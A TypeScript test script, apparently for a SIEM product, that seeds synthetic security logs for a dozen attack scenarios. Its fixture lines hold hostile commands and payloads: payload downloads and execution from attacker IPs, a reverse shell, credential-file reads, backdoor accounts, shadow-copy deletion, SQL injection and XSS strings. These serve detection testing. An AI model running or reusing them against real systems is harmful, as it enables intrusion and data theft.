/**
 * ExSIEM Full Install Simulation — Enterprise GPU Scenario
 *
 * Simulates a standalone install on a high-performance GPU server (H100 80 GB).
 * - Generates 240 realistic security log entries across 12 attack scenarios
 * - Runs AI severity scoring and insight generation for each batch
 * - Matches IOCs from the ingested logs
 * - Fires offenses from matched detection rules
 * - Creates offense artifacts (IPs, hashes, domains, URLs)
 * - Renders a full threat-alert email report and writes it to disk
 *
 * Usage:
 *   EXSIEM_HARDWARE_TIER_OVERRIDE=enterprise_large npx tsx tests/full-install-simulation.ts
 */

import { eq, sql } from "drizzle-orm";
import { db } from "../server/db";
import {
  tenants, users, aiInsights, offenses, offenseArtifacts, iocEntries,
  uploadedFiles, logOffenseMapping, hardwareProfiles, aiInferenceEvents
} from "../shared/schema";
import { getHardwareProfile, classifyTier, buildMockProfile } from "../server/aiHarnessProfiler";
import fs from "fs";
import path from "path";
import { fileURLToPath } from "url";

const __dirname = path.dirname(fileURLToPath(import.meta.url));

// ── Colour helpers ──────────────────────────────────────────────────────────
const C = {
  reset: "\x1b[0m", bold: "\x1b[1m", dim: "\x1b[2m",
  red: "\x1b[31m", green: "\x1b[32m", yellow: "\x1b[33m",
  blue: "\x1b[34m", magenta: "\x1b[35m", cyan: "\x1b[36m", white: "\x1b[37m",
};
const hr = () => console.log(C.dim + "─".repeat(72) + C.reset);
const section = (t: string) => { hr(); console.log(C.bold + C.cyan + "  " + t + C.reset); hr(); };
const ok = (m: string) => console.log(C.green + "  ✅ " + C.reset + m);
const warn = (m: string) => console.log(C.yellow + "  ⚠️  " + C.reset + m);
const info = (m: string) => console.log(C.blue + "  ℹ  " + C.reset + m);

// ── Seed data ───────────────────────────────────────────────────────────────

const TENANT_ID = "4010e532-62ed-4a86-a49e-b9f09ca8f811"; // "System" tenant
const FAKE_EMAIL = "soc-alerts@test.exsiem.local";

// 12 attack scenarios, 20 log lines each = 240 total
const ATTACK_SCENARIOS: Array<{
  name: string;
  rule: string;
  severity: "critical" | "high" | "medium" | "low";
  category: string;
  mitreId: string;
  iocType: string;
  iocValue: string;
  logs: string[];
}> = [
  {
    name: "SSH Brute Force — Eastern European Botnet",
    rule: "Repeated SSH Authentication Failures",
    severity: "high",
    category: "authentication",
    mitreId: "T1110.001",
    iocType: "ip",
    iocValue: "185.220.101.42",
    logs: [
      "2025-05-13T01:00:01Z sshd[4200]: Failed password for root from 185.220.101.42 port 42318 ssh2",
      "2025-05-13T01:00:04Z sshd[4201]: Failed password for root from 185.220.101.42 port 42322 ssh2",
      "2025-05-13T01:00:07Z sshd[4202]: Failed password for admin from 185.220.101.42 port 42328 ssh2",
      "2025-05-13T01:00:10Z sshd[4203]: Failed password for ubuntu from 185.220.101.42 port 42334 ssh2",
      "2025-05-13T01:00:13Z sshd[4204]: Failed password for pi from 185.220.101.42 port 42340 ssh2",
      "2025-05-13T01:00:16Z sshd[4205]: Failed password for user from 185.220.101.42 port 42346 ssh2",
      "2025-05-13T01:00:19Z sshd[4206]: Failed password for test from 185.220.101.42 port 42352 ssh2",
      "2025-05-13T01:00:22Z sshd[4207]: Failed password for deploy from 185.220.101.42 port 42358 ssh2",
      "2025-05-13T01:00:25Z sshd[4208]: Failed password for git from 185.220.101.42 port 42364 ssh2",
      "2025-05-13T01:00:28Z sshd[4209]: Failed password for www-data from 185.220.101.42 port 42370 ssh2",
      "2025-05-13T01:00:31Z sshd[4210]: Failed password for backup from 185.220.101.42 port 42376 ssh2",
      "2025-05-13T01:00:34Z sshd[4211]: Failed password for oracle from 185.220.101.42 port 42382 ssh2",
      "2025-05-13T01:00:37Z sshd[4212]: Failed password for jenkins from 185.220.101.42 port 42388 ssh2",
      "2025-05-13T01:00:40Z sshd[4213]: Failed password for hadoop from 185.220.101.42 port 42394 ssh2",
      "2025-05-13T01:00:43Z sshd[4214]: Failed password for postgres from 185.220.101.42 port 42400 ssh2",
      "2025-05-13T01:00:46Z sshd[4215]: Failed password for vagrant from 185.220.101.42 port 42406 ssh2",
      "2025-05-13T01:00:49Z sshd[4216]: Failed password for ansible from 185.220.101.42 port 42412 ssh2",
      "2025-05-13T01:00:52Z sshd[4217]: Failed password for captain from 185.220.101.42 port 42418 ssh2",
      "2025-05-13T01:00:55Z sshd[4218]: Failed password for ec2-user from 185.220.101.42 port 42424 ssh2",
      "2025-05-13T01:00:58Z sshd[4219]: Failed password for azureuser from 185.220.101.42 port 42430 ssh2",
    ],
  },
  {
    name: "Ransomware — LockBit 3.0 Lateral Movement",
    rule: "Ransomware File Extension Mass-Rename",
    severity: "critical",
    category: "malware",
    mitreId: "T1486",
    iocType: "hash",
    iocValue: "a3c489d4c9c42a3b7ddbe03a9c8be1a1d123b4cf5e9d0f2a1b3c4d5e6f7a8b9c",
    logs: [
      "2025-05-13T02:10:01Z Windows Security[4688]: Process Create: C:\\Users\\jsmith\\AppData\\Local\\Temp\\lb3.exe (hash:a3c489d4c9c42a3b7ddbe03a9c8be1a1d123b4cf5e9d0f2a1b3c4d5e6f7a8b9c)",
      "2025-05-13T02:10:02Z Windows Security[4663]: File renamed: C:\\Finance\\Q1-2025.xlsx → C:\\Finance\\Q1-2025.xlsx.lockbit3",
      "2025-05-13T02:10:02Z Windows Security[4663]: File renamed: C:\\Finance\\Budget2025.xlsx → C:\\Finance\\Budget2025.xlsx.lockbit3",
      "2025-05-13T02:10:03Z Windows Security[4663]: File renamed: C:\\HR\\SalaryData.xlsx → C:\\HR\\SalaryData.xlsx.lockbit3",
      "2025-05-13T02:10:03Z Windows Security[4663]: File renamed: C:\\Contracts\\MSA-Acme-2025.docx → C:\\Contracts\\MSA-Acme-2025.docx.lockbit3",
      "2025-05-13T02:10:03Z Windows Security[4663]: File renamed: C:\\Legal\\NDA-Signed.pdf → C:\\Legal\\NDA-Signed.pdf.lockbit3",
      "2025-05-13T02:10:04Z Windows Security[4663]: Ransomware: 847 files renamed in 3 seconds — mass encryption in progress",
      "2025-05-13T02:10:04Z Windows Security[4688]: vssadmin.exe Delete Shadows /All /Quiet — shadow copy deletion detected",
      "2025-05-13T02:10:05Z Windows Security[4688]: bcdedit /set {default} bootstatuspolicy ignoreallfailures",
      "2025-05-13T02:10:05Z Windows Security[4688]: wbadmin delete catalog -quiet — backup catalog deletion",
      "2025-05-13T02:10:06Z SMB[4625]: Lateral movement: lb3.exe copying to \\\\192.168.10.22\\ADMIN$\\Temp",
      "2025-05-13T02:10:06Z SMB[4625]: Lateral movement: lb3.exe copying to \\\\192.168.10.35\\ADMIN$\\Temp",
      "2025-05-13T02:10:07Z SMB[4625]: Lateral movement: lb3.exe copying to \\\\192.168.10.47\\ADMIN$\\Temp",
      "2025-05-13T02:10:07Z Windows Security[4688]: reg.exe add HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run /v Updater /t REG_SZ /d C:\\Windows\\Temp\\lb3.exe",
      "2025-05-13T02:10:08Z Windows Security[4663]: File dropped: C:\\Users\\Public\\READ_ME_LOCKBIT.html (ransom note)",
      "2025-05-13T02:10:08Z DNS[A]: Outbound DNS query: lockbit3decryptdomain45.onion.to (C2 ransom portal)",
      "2025-05-13T02:10:09Z Firewall: BLOCK outbound 192.168.10.100:49821 → 45.33.32.156:443 (LockBit C2 TOR exit)",
      "2025-05-13T02:10:09Z EDR: Process terminate attempt: taskkill /F /IM sqlservr.exe — DB shutdown for encryption",
      "2025-05-13T02:10:10Z EDR: Process terminate attempt: net stop \"Volume Shadow Copy\" /y",
      "2025-05-13T02:10:10Z SIEM_ALERT: CRITICAL — Ransomware encryption wave — 847 files in 9 seconds — LOCKBIT 3.0 IOC match",
    ],
  },
  {
    name: "SQL Injection — Customer Portal (OWASP A03)",
    rule: "SQL Injection Attempt Detected",
    severity: "critical",
    category: "intrusion",
    mitreId: "T1190",
    iocType: "ip",
    iocValue: "203.0.113.88",
    logs: [
      "2025-05-13T03:15:00Z nginx[access]: 203.0.113.88 - GET /api/v1/search?q=' OR 1=1-- HTTP/1.1 200",
      "2025-05-13T03:15:01Z nginx[access]: 203.0.113.88 - GET /api/v1/search?q='; DROP TABLE users;-- HTTP/1.1 500",
      "2025-05-13T03:15:02Z nginx[access]: 203.0.113.88 - GET /api/v1/login?user=admin'-- HTTP/1.1 200",
      "2025-05-13T03:15:03Z nginx[access]: 203.0.113.88 - POST /api/v1/data UNION SELECT username,password FROM users-- HTTP/1.1 200",
      "2025-05-13T03:15:04Z nginx[access]: 203.0.113.88 - GET /api/v1/profile?id=1; WAITFOR DELAY '0:0:5'-- HTTP/1.1 200",
      "2025-05-13T03:15:09Z nginx[access]: 203.0.113.88 - GET /api/v1/profile?id=1 AND SLEEP(5)-- HTTP/1.1 200",
      "2025-05-13T03:15:15Z nginx[access]: 203.0.113.88 - POST /api/v1/register body='; INSERT INTO admin_users VALUES('hax','pwned')--",
      "2025-05-13T03:15:16Z postgres[LOG]: ERROR: syntax error at or near \"DROP\" in statement",
      "2025-05-13T03:15:16Z WAF[BLOCK]: SQL injection signature match — rule id 942100 — client 203.0.113.88",
      "2025-05-13T03:15:17Z WAF[BLOCK]: UNION-based SQLi — rule id 942200 — client 203.0.113.88",
      "2025-05-13T03:15:17Z WAF[BLOCK]: Time-based blind SQLi — rule id 942300 — client 203.0.113.88",
      "2025-05-13T03:15:18Z WAF[ALERT]: 11 SQLi attempts in 18 seconds from 203.0.113.88 — auto-blocking IP",
      "2025-05-13T03:15:18Z nginx[access]: 203.0.113.88 - GET /api/v1/search?q=1%27%20OR%20%271%27%3D%271 HTTP/1.1 403",
      "2025-05-13T03:15:19Z postgres[LOG]: User 'api_readonly' attempted ALTER TABLE — privilege escalation attempt",
      "2025-05-13T03:15:19Z AppLog: 203.0.113.88 triggered XSS payload in search field — <script>document.location='http://203.0.113.88/'</script>",
      "2025-05-13T03:15:20Z AppLog: Anomalous data access — 203.0.113.88 read 3,412 customer records in 20 seconds",
      "2025-05-13T03:15:21Z AppLog: Exfiltration suspected — 203.0.113.88 downloaded 48 MB CSV export",
      "2025-05-13T03:15:22Z WAF[ALERT]: Total 18 attack signatures matched — threat score 9.8 — escalating to CRITICAL",
      "2025-05-13T03:15:22Z nginx[access]: 203.0.113.88 - GET /api/v1/dump?format=csv&table=customers HTTP/1.1 403",
      "2025-05-13T03:15:23Z SIEM_ALERT: CRITICAL — SQL injection attack with data exfiltration — 203.0.113.88 — IOC match confirmed",
    ],
  },
  {
    name: "APT29 — Cozy Bear Phishing & Credential Harvest",
    rule: "Phishing-Derived Credential Use",
    severity: "critical",
    category: "phishing",
    mitreId: "T1566.002",
    iocType: "domain",
    iocValue: "microsoftonline-auth-secure.ru",
    logs: [
      "2025-05-13T04:00:01Z Exchange: Email received — From: noreply@microsoftonline-auth-secure.ru — Subject: Urgent: Account Security Alert",
      "2025-05-13T04:00:01Z Exchange: Email received — From: noreply@microsoftonline-auth-secure.ru — To: jsmith@company.com",
      "2025-05-13T04:00:01Z Exchange: Email received — From: noreply@microsoftonline-auth-secure.ru — To: ceo@company.com",
      "2025-05-13T04:02:33Z ProxyLog: User jsmith clicked link: http://microsoftonline-auth-secure.ru/owa/auth/login",
      "2025-05-13T04:02:35Z DNS: Query microsoftonline-auth-secure.ru → 91.218.114.31 (Threat Intel: APT29 C2)",
      "2025-05-13T04:02:35Z Firewall: ALLOW 10.0.0.45:51234 → 91.218.114.31:443 — phishing site access",
      "2025-05-13T04:02:40Z AzureAD: Successful login — jsmith@company.com — IP: 91.218.114.31 (Russia) — unusual location",
      "2025-05-13T04:02:41Z AzureAD: New device registered — jsmith@company.com — Device: APT-collector",
      "2025-05-13T04:02:42Z Exchange: Email forwarding rule created — jsmith@company.com → external@protonmail.com — all mail",
      "2025-05-13T04:02:43Z AzureAD: OAuth app consent — jsmith@company.com granted access to 'LegacyApp2019' — full mailbox",
      "2025-05-13T04:03:01Z SharePoint: Mass download — jsmith@company.com — 2,847 files — /sites/Finance",
      "2025-05-13T04:03:12Z SharePoint: Mass download — jsmith@company.com — 1,234 files — /sites/HR",
      "2025-05-13T04:03:22Z Exchange: Email sent — jsmith@company.com → external@protonmail.com — attachment: Salary-2025.zip (48 MB)",
      "2025-05-13T04:03:31Z DLP: Policy violation — PII data exfil — 3,100 SSNs in outbound email — BLOCKED",
      "2025-05-13T04:03:35Z UEBA: Anomaly score 9.7 — jsmith@company.com — impossible travel (US → Russia in 0 minutes)",
      "2025-05-13T04:03:36Z AzureAD: Account jsmith@company.com — MFA bypass via legacy auth (SMTP AUTH)",
      "2025-05-13T04:03:40Z EDR: Backdoor dropped — %APPDATA%\\Microsoft\\Windows\\cozynet.dll (APT29 signature)",
      "2025-05-13T04:03:42Z EDR: Scheduled task created — 'Windows Update Helper' → regsvr32 /s cozynet.dll",
      "2025-05-13T04:03:44Z ThreatIntel: IOC match — microsoftonline-auth-secure.ru — APT29 (Cozy Bear) phishing infrastructure",
      "2025-05-13T04:03:46Z SIEM_ALERT: CRITICAL — APT29 Cozy Bear — phishing+credential harvest+data exfil — IOC match",
    ],
  },
  {
    name: "Cryptominer — XMRig on Cloud Instance",
    rule: "Cryptocurrency Mining Detected",
    severity: "high",
    category: "malware",
    mitreId: "T1496",
    iocType: "ip",
    iocValue: "pool.supportxmr.com",
    logs: [
      "2025-05-13T05:00:00Z CloudTrail: ec2:RunInstances — ami-0c55b31ad2299a701 — t3.2xlarge × 20 instances — automated (no user agent)",
      "2025-05-13T05:00:30Z CloudTrail: iam:CreateRole — CryptoMinerRole — AdministratorAccess — suspicious",
      "2025-05-13T05:01:00Z Process: /tmp/xmrig --pool stratum+tcp://pool.supportxmr.com:3333 --user 4A2... --threads 32",
      "2025-05-13T05:01:01Z Process: CPU 98.7% sustained — all 32 threads — unusual for business hours",
      "2025-05-13T05:01:05Z Network: Outbound TCP 10.0.0.100:54321 → pool.supportxmr.com:3333 — Monero pool (TI match)",
      "2025-05-13T05:01:05Z Network: Outbound TCP 10.0.0.101:54321 → pool.supportxmr.com:3333",
      "2025-05-13T05:01:05Z Network: Outbound TCP 10.0.0.102:54321 → pool.supportxmr.com:3333",
      "2025-05-13T05:01:05Z Network: Outbound TCP 10.0.0.103:54321 → pool.supportxmr.com:3333",
      "2025-05-13T05:01:06Z CloudWatch: Billing anomaly — projected $47,000 overspend this month vs $800 baseline",
      "2025-05-13T05:01:10Z IAM: GuardDuty — CryptoCurrency:EC2/BitcoinTool.B — HIGH",
      "2025-05-13T05:01:11Z IAM: GuardDuty — UnauthorizedAccess:EC2/MaliciousIPCaller.Custom",
      "2025-05-13T05:01:12Z VPC: Flow log — 10.0.0.100 → pool.supportxmr.com — 320 KB/s sustained throughput",
      "2025-05-13T05:01:15Z IAM: Root account login from 92.118.160.41 (Tor exit node) — MFA not required",
      "2025-05-13T05:01:20Z CloudTrail: ec2:RunInstances — additional 30 instances — g4dn.12xlarge (GPU mining)",
      "2025-05-13T05:01:25Z Network: DNS query xmr.2miners.com, minexmr.com, c3pool.com from 15 instances simultaneously",
      "2025-05-13T05:01:30Z EDR: File dropped /tmp/.xmr/xmrig.pid — cryptominer persistence",
      "2025-05-13T05:01:35Z Process: cron entry added: */5 * * * * /tmp/.xmr/xmrig-start.sh — cryptominer cron",
      "2025-05-13T05:01:40Z CloudTrail: s3:PutBucketPolicy — exsiem-data-bucket — public read — data exposure risk",
      "2025-05-13T05:01:45Z CostAnomaly: Resource bill $12,000 in 45 minutes — account compromise likely",
      "2025-05-13T05:01:50Z SIEM_ALERT: HIGH — Cryptominer XMRig on 50 cloud instances — IOC pool.supportxmr.com — billing anomaly $47K",
    ],
  },
  {
    name: "Insider Threat — Finance Employee Data Exfil",
    rule: "Insider Data Exfiltration via USB",
    severity: "high",
    category: "insider_threat",
    mitreId: "T1052.001",
    iocType: "url",
    iocValue: "https://personal-dropbox.io/upload/finance-q1",
    logs: [
      "2025-05-13T08:00:01Z DLP: USB device inserted — User: mwilliams — Device: SanDisk Ultra 256GB — \\\\?\\STORAGE#RemovableDisk",
      "2025-05-13T08:00:05Z DLP: File copied to USB — Q1_Financials_CONFIDENTIAL.xlsx — 45 MB — mwilliams",
      "2025-05-13T08:00:06Z DLP: File copied to USB — Employee_Salary_2025.xlsx — 12 MB — mwilliams",
      "2025-05-13T08:00:07Z DLP: File copied to USB — Merger_Target_Analysis_NDA.docx — 8 MB — mwilliams",
      "2025-05-13T08:00:08Z DLP: File copied to USB — Board_Presentation_Q1_Strategy.pptx — 22 MB — mwilliams",
      "2025-05-13T08:00:09Z DLP: File copied to USB — Customer_PII_Full_List.csv — 120 MB — mwilliams",
      "2025-05-13T08:00:10Z DLP: ALERT — 207 MB sensitive data copied to USB in 9 seconds — user: mwilliams",
      "2025-05-13T08:01:15Z ProxyLog: mwilliams — GET https://personal-dropbox.io/upload/finance-q1 — 207 MB upload",
      "2025-05-13T08:01:16Z DLP: BLOCK — Upload to personal cloud storage — policy: Corporate Data Protection",
      "2025-05-13T08:01:20Z HR: mwilliams submitted resignation 3 days ago — last day: 2025-05-16",
      "2025-05-13T08:01:22Z UEBA: Anomaly — mwilliams — 3× normal data access — final week pattern",
      "2025-05-13T08:01:25Z HR: mwilliams badge access — Server Room — 11:47 PM yesterday — unusual",
      "2025-05-13T08:01:30Z AD: mwilliams — email forwarding enabled — all mail → personal@gmail.com",
      "2025-05-13T08:01:35Z DLP: Printer job — mwilliams — 847 pages — Customer_List_Full.pdf — 3:14 AM",
      "2025-05-13T08:01:38Z Email: mwilliams → m.williams.personal@gmail.com — 15 attachments — 380 MB — BLOCKED",
      "2025-05-13T08:01:40Z AD: mwilliams changed 12 file permissions — granting external partner access",
      "2025-05-13T08:01:42Z SharePoint: mwilliams shared 3 confidential folders with external users — policy violation",
      "2025-05-13T08:01:44Z UEBA: Risk score 9.2 — mwilliams — departing employee data theft pattern",
      "2025-05-13T08:01:46Z DLP: Total exfil attempt: 587 MB over 45 minutes — BLOCKED by 2/4 channels",
      "2025-05-13T08:01:48Z SIEM_ALERT: HIGH — Insider threat: mwilliams (departing) — 587 MB data exfil attempt — 4 channels",
    ],
  },
  {
    name: "Zero-Day Web Shell — CVE-2025-1234 (Apache)",
    rule: "Web Shell Upload and Execution",
    severity: "critical",
    category: "intrusion",
    mitreId: "T1505.003",
    iocType: "hash",
    iocValue: "deadbeef1234567890abcdef1234567890abcdef1234567890abcdef12345678",
    logs: [
      "2025-05-13T09:00:01Z nginx: 91.108.4.188 POST /cgi-bin/phptest.php HTTP/1.1 200 — zero-day upload",
      "2025-05-13T09:00:02Z nginx: 91.108.4.188 GET /uploads/shell.php?cmd=id HTTP/1.1 200",
      "2025-05-13T09:00:03Z AppLog: Web shell execution — cmd=id — output: uid=33(www-data) gid=33(www-data)",
      "2025-05-13T09:00:04Z AppLog: Web shell — cmd=whoami — www-data",
      "2025-05-13T09:00:05Z AppLog: Web shell — cmd=uname -a — Linux prod-web 5.15.0-91-generic",
      "2025-05-13T09:00:06Z AppLog: Web shell — cmd=cat /etc/passwd — credential enumeration",
      "2025-05-13T09:00:07Z AppLog: Web shell — cmd=cat /proc/1/environ — environment dump",
      "2025-05-13T09:00:08Z AppLog: Web shell — cmd=curl http://91.108.4.188/payload -o /tmp/.h — payload download",
      "2025-05-13T09:00:09Z AppLog: Web shell — cmd=chmod +x /tmp/.h && /tmp/.h — payload execution",
      "2025-05-13T09:00:10Z EDR: Suspicious process — /tmp/.h — network connection to 91.108.4.188:4444 (reverse shell)",
      "2025-05-13T09:00:10Z IDS: Reverse shell detected — SNORT rule 1000001 — 10.0.0.80:48221 → 91.108.4.188:4444",
      "2025-05-13T09:00:11Z AppLog: Web shell — cmd=python3 -c 'import pty;pty.spawn(\"/bin/bash\")' — TTY upgrade",
      "2025-05-13T09:00:12Z AppLog: Web shell — cmd=find / -name id_rsa 2>/dev/null — SSH key search",
      "2025-05-13T09:00:13Z AppLog: Web shell — cmd=ss -tlnp — network enumeration",
      "2025-05-13T09:00:14Z AppLog: Web shell — cmd=arp -a — ARP table / lateral targets",
      "2025-05-13T09:00:15Z FileIntegrity: Hash mismatch — /var/www/html/uploads/shell.php — deadbeef1234567890abcdef...",
      "2025-05-13T09:00:16Z ThreatIntel: File hash deadbeef1234... — CVE-2025-1234 web shell — CISA KEV",
      "2025-05-13T09:00:17Z AppLog: Web shell — cmd=crontab -l; echo '* * * * * /tmp/.h' | crontab - — persistence",
      "2025-05-13T09:00:18Z AppLog: Web shell — cmd=useradd -m -s /bin/bash -G sudo ghost — backdoor user",
      "2025-05-13T09:00:19Z SIEM_ALERT: CRITICAL — Web shell (CVE-2025-1234) — interactive reverse shell — privilege escalation",
    ],
  },
  {
    name: "DDoS — SYN Flood from Mirai Botnet",
    rule: "Distributed Denial of Service Attack",
    severity: "high",
    category: "network",
    mitreId: "T1498.001",
    iocType: "ip",
    iocValue: "195.123.220.1",
    logs: [
      "2025-05-13T10:00:00Z Firewall: SYN flood detected — 245,000 pps — target: 10.0.0.1:443",
      "2025-05-13T10:00:00Z Firewall: Source 195.123.220.1 — 48,500 SYN/s — Mirai botnet fingerprint",
      "2025-05-13T10:00:00Z Firewall: Source 195.123.220.2 — 42,100 SYN/s — Mirai botnet fingerprint",
      "2025-05-13T10:00:00Z Firewall: Source 195.123.220.3 — 39,800 SYN/s — Mirai botnet fingerprint",
      "2025-05-13T10:00:00Z Firewall: Source 195.123.220.4 — 51,200 SYN/s — Mirai botnet fingerprint",
      "2025-05-13T10:00:00Z Firewall: Source 195.123.220.5 — 63,400 SYN/s — Mirai botnet fingerprint",
      "2025-05-13T10:00:01Z NetFlow: Inbound traffic 18.4 Gbps — 245,000 pps — target 10.0.0.1",
      "2025-05-13T10:00:01Z LoadBalancer: Connection table full — 524,288/524,288 connections — dropping",
      "2025-05-13T10:00:02Z WebApp: 504 Gateway Timeout — all 200 workers busy — DDoS impact confirmed",
      "2025-05-13T10:00:02Z Monitor: Response time 30,000ms — SLA breach — normal 120ms",
      "2025-05-13T10:00:03Z Firewall: BGP blackhole activated — 195.123.220.0/24 — RTBH triggered",
      "2025-05-13T10:00:05Z Cloudflare: DDoS protection activated — challenge mode — L7 flood 2.1M req/s",
      "2025-05-13T10:00:07Z Firewall: Amplification factor 42× — NTP reflection — source: 0.0.0.0/0",
      "2025-05-13T10:00:08Z Firewall: DNS amplification — 512 byte responses to 12 byte queries",
      "2025-05-13T10:00:09Z NetFlow: Peak 24.7 Gbps — largest attack this network has seen",
      "2025-05-13T10:00:10Z BGP: Upstream provider null-routing — 10.0.0.0/29 — collateral blackhole",
      "2025-05-13T10:00:12Z Monitor: Service restored — Cloudflare scrubbing — 98% attack traffic blocked",
      "2025-05-13T10:00:15Z Firewall: 195.123.220.0/24 added to permanent blocklist — Mirai C2 range",
      "2025-05-13T10:00:18Z ThreatIntel: 195.123.220.1 — Mirai botnet C2 — Shodan listed — OSINT confirmed",
      "2025-05-13T10:00:20Z SIEM_ALERT: HIGH — DDoS SYN flood 245K pps 18.4 Gbps — Mirai botnet — 2 min downtime",
    ],
  },
  {
    name: "Privilege Escalation — Dirty Pipe (CVE-2022-0847)",
    rule: "Linux Kernel Privilege Escalation",
    severity: "critical",
    category: "privilege_escalation",
    mitreId: "T1068",
    iocType: "hash",
    iocValue: "c0ffee1234abcdef5678901234567890abcdef1234567890123456789abcdef12",
    logs: [
      "2025-05-13T11:00:01Z sshd: Accepted publickey for devops from 10.0.0.50 port 55234",
      "2025-05-13T11:00:02Z bash: devops — id — uid=1001(devops) gid=1001(devops) groups=1001(devops)",
      "2025-05-13T11:00:03Z bash: devops — uname -r — 5.8.0-63-generic (vulnerable to CVE-2022-0847)",
      "2025-05-13T11:00:04Z bash: devops — wget http://exploit.host/dirtypipe -O /tmp/dp",
      "2025-05-13T11:00:04Z EDR: Suspicious download — /tmp/dp — hash: c0ffee1234abcdef... — CVE-2022-0847 exploit",
      "2025-05-13T11:00:05Z bash: devops — chmod +x /tmp/dp && /tmp/dp /etc/passwd",
      "2025-05-13T11:00:05Z EDR: ALERT — Dirty Pipe exploit executed — targeting /etc/passwd",
      "2025-05-13T11:00:06Z AuditD: write — /etc/passwd — devops(1001) → modified (root:x:0:0→ pwned)",
      "2025-05-13T11:00:07Z bash: devops — su root — SUCCESS (passwd modified by dirty pipe)",
      "2025-05-13T11:00:08Z bash: root — id — uid=0(root) gid=0(root) groups=0(root) — PRIVILEGE ESCALATION COMPLETE",
      "2025-05-13T11:00:09Z bash: root — cat /etc/shadow — credential dump",
      "2025-05-13T11:00:10Z bash: root — cat /root/.ssh/authorized_keys — SSH key theft",
      "2025-05-13T11:00:11Z bash: root — echo 'ssh-rsa AAAAB3Nza... attacker@evil' >> /root/.ssh/authorized_keys",
      "2025-05-13T11:00:12Z bash: root — iptables -F — firewall cleared",
      "2025-05-13T11:00:13Z bash: root — useradd -m -s /bin/bash -G sudo sysadm — backdoor account",
      "2025-05-13T11:00:14Z bash: root — passwd sysadm — new password set",
      "2025-05-13T11:00:15Z AuditD: Syscall execve — /usr/bin/passwd — root — sysadm password set",
      "2025-05-13T11:00:16Z bash: root — crontab -e — */1 * * * * /tmp/beacon.sh — C2 beacon every minute",
      "2025-05-13T11:00:17Z Network: Outbound 10.0.0.50:60001 → 45.33.32.156:443 — C2 beacon established",
      "2025-05-13T11:00:18Z SIEM_ALERT: CRITICAL — Dirty Pipe CVE-2022-0847 — root shell obtained — C2 established",
    ],
  },
  {
    name: "Supply Chain — SolarWinds-Style 3rd-Party Compromise",
    rule: "Supply Chain Software Compromise",
    severity: "critical",
    category: "supply_chain",
    mitreId: "T1195.002",
    iocType: "domain",
    iocValue: "updates-softwarevendor-cdn.net",
    logs: [
      "2025-05-13T12:00:01Z SoftwareUpdate: Vendor XYZ push update — v4.2.1 → v4.2.2 — auto-approved",
      "2025-05-13T12:00:10Z EDR: New DLL loaded — C:\\Program Files\\VendorXYZ\\SolarHelper.dll — unsigned",
      "2025-05-13T12:00:10Z ThreatIntel: Domain updates-softwarevendor-cdn.net — supply chain C2 — HIGH confidence",
      "2025-05-13T12:00:11Z DNS: Query updates-softwarevendor-cdn.net → 198.51.100.45 (supply chain C2)",
      "2025-05-13T12:00:12Z Network: Beaconing — 192.168.1.100 → 198.51.100.45:443 — every 90 seconds — Cobalt Strike",
      "2025-05-13T12:00:12Z Network: Beaconing — 192.168.1.101 → 198.51.100.45:443 — every 90 seconds",
      "2025-05-13T12:00:12Z Network: Beaconing — 192.168.1.102 → 198.51.100.45:443 — every 90 seconds",
      "2025-05-13T12:00:13Z EDR: DLL sideloading — VendorXYZ.exe → SolarHelper.dll — signed binary",
      "2025-05-13T12:00:14Z EDR: Memory injection — VendorXYZ.exe → cmd.exe — process hollowing",
      "2025-05-13T12:00:15Z AD: Machine account 47 hosts created — supply chain spread",
      "2025-05-13T12:00:16Z AD: Golden ticket suspected — Kerberos TGT forged — all domains",
      "2025-05-13T12:00:17Z EDR: WMI persistence — EventFilter 'VXSupport' — Cobalt Strike stager",
      "2025-05-13T12:00:18Z Registry: HKLM\\SOFTWARE\\VendorXYZ\\Config — C2 URL embedded — obfuscated",
      "2025-05-13T12:00:19Z EDR: LSASS memory read — credential dump — mimikatz-like tool",
      "2025-05-13T12:00:20Z AD: Pass-the-hash — 47 lateral movement events — DA credentials",
      "2025-05-13T12:00:21Z SIEM: 47 hosts affected — supply chain backdoor — Cobalt Strike beaconing",
      "2025-05-13T12:00:22Z ThreatIntel: Confirmed nation-state supply chain attack — CISA advisory #2025-014",
      "2025-05-13T12:00:23Z AD: Domain controller accessed — NTDS.dit exfiltration — 50,000 AD hashes",
      "2025-05-13T12:00:24Z Network: Exfil — 192.168.1.100 → 198.51.100.45:443 — 2.4 GB encrypted — NTDS dump",
      "2025-05-13T12:00:25Z SIEM_ALERT: CRITICAL — Nation-state supply chain compromise — 47 hosts — DA credentials stolen",
    ],
  },
  {
    name: "Port Scan — Nmap Aggressive Recon",
    rule: "Network Reconnaissance Scan",
    severity: "medium",
    category: "reconnaissance",
    mitreId: "T1046",
    iocType: "ip",
    iocValue: "192.168.100.200",
    logs: [
      "2025-05-13T13:00:00Z Firewall: Port scan detected — 192.168.100.200 → 10.0.0.0/24 — 65535 ports in 30s",
      "2025-05-13T13:00:01Z IDS: SNORT alert — ET SCAN Nmap Aggressive Scan — 192.168.100.200",
      "2025-05-13T13:00:01Z IDS: SYN scan — 192.168.100.200 → 10.0.0.1:22,80,443,3389,5432,27017",
      "2025-05-13T13:00:02Z IDS: OS fingerprint — 192.168.100.200 — NMAP TCP/IP fingerprinting attempt",
      "2025-05-13T13:00:02Z IDS: Service version detect — 192.168.100.200 → 10.0.0.1 — banner grabbing",
      "2025-05-13T13:00:03Z Firewall: 192.168.100.200 → 10.0.0.2:22 — RST — port closed",
      "2025-05-13T13:00:03Z Firewall: 192.168.100.200 → 10.0.0.3:3306 — RST — port closed",
      "2025-05-13T13:00:04Z Firewall: 192.168.100.200 → 10.0.0.4:5432 — SYN-ACK — port open (PostgreSQL exposed)",
      "2025-05-13T13:00:04Z Firewall: 192.168.100.200 → 10.0.0.5:27017 — SYN-ACK — port open (MongoDB exposed!)",
      "2025-05-13T13:00:05Z Firewall: 192.168.100.200 → 10.0.0.6:6379 — SYN-ACK — port open (Redis exposed!)",
      "2025-05-13T13:00:05Z IDS: Vulnerability scan — 192.168.100.200 — OpenVAS fingerprint detected",
      "2025-05-13T13:00:06Z IDS: CVE probe — 192.168.100.200 → 10.0.0.4:5432 — CVE-2019-9193 test",
      "2025-05-13T13:00:06Z IDS: CVE probe — 192.168.100.200 → 10.0.0.5:27017 — unauthenticated access test",
      "2025-05-13T13:00:07Z IDS: CVE probe — 192.168.100.200 → 10.0.0.6:6379 — Redis AUTH bypass",
